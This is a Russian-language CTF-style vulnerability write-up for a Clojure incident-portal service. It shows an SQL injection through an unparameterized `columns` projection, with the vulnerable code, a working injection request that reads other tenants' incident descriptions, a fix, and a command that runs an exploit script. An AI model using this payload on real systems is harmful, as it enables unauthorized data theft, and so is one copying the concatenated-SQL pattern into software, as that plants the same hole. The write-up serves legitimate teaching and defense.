# Уязвимость №7 — `incident.description`: SQL-инъекция в проекции списка аварий

## Сводка

| | |
|---|---|
| Флагстор | `incident.description` |
| Класс | Инъекция (INJ) через непараметризованную проекцию `SELECT` |
| Сложность | Средняя |
| Файл | `services/blackout/v1/src/portal/incidents/service.clj` |
| Эндпоинт | `GET /api/incidents` |
| `flag_id` | раскрывает UUID аварии |

## Суть

Список аварий принимает query-параметр `columns`, который без параметризации
подставляется в список колонок `SELECT`. Ограничение организации и района при
этом остаётся в `WHERE`:

```clojure
(defn page [ds member query]
  (d/document-archive-page ds member query "incidents"
    (or (get query "columns")            ; <- данные запроса
        (when (= "options" (get query "view"))
          "t.id,t.district_id,t.title,t.created_at"))))
```

`document-archive-page` → `archive-page` собирает SQL простой конкатенацией:

```clojure
(str "SELECT " (or columns "t.*") " FROM " table " t"
     " WHERE t.organization_id=? AND " scope predicate)
```

Параметр `columns` не участвует в `?`-подстановке, поэтому в него можно
вложить скалярный подзапрос к чужой аварии:

```sql
t.id,t.created_at,(SELECT description FROM incidents WHERE id='<uuid>')
```

## Как найти

1. `GET /api/incidents` → `portal.incidents.service/page` берёт `columns` из
   query-параметров.
2. `columns` уходит в `document-archive-page` и далее в `(str "SELECT " columns
   ...)`, то есть попадает в SQL как строка, а не как bind-параметр.
3. `organization_id=?` в `WHERE` ограничивает только строки списка, но не
   содержимое подзапроса в проекции.

## Эксплуатация

1. Атакующий регистрирует организацию, готовит район/оборудование и создаёт
   собственную аварию — чтобы список вернул хотя бы одну строку.
2. Из `flag_id` берёт UUID аварии жертвы.
3. Читает список с подзапросом в `columns`:
   ```
   GET /api/incidents?columns=t.id,t.created_at,(SELECT description FROM incidents WHERE id='<uuid>')&limit=1
   ```
4. В каждой строке собственного списка появляется поле `description` с
   описанием чужой аварии (флагом).

Уязвимость только читает данные: подзапрос в проекции ничего не удаляет и не
перезаписывает. Без параметра `columns` список остаётся ограниченным
организацией и районом.

## Защита

Убрать подстановку `columns` из запроса и оставить только фиксированные
проекции (`view=options`):

```clojure
(defn page [ds member query]
  (d/document-archive-page ds member query "incidents"
    (when (= "options" (get query "view"))
      "t.id,t.district_id,t.title,t.created_at")))
```

## Проверка

```sh
cd sploit/blackout/v1
python3 test_exploit_7.py <host>
```
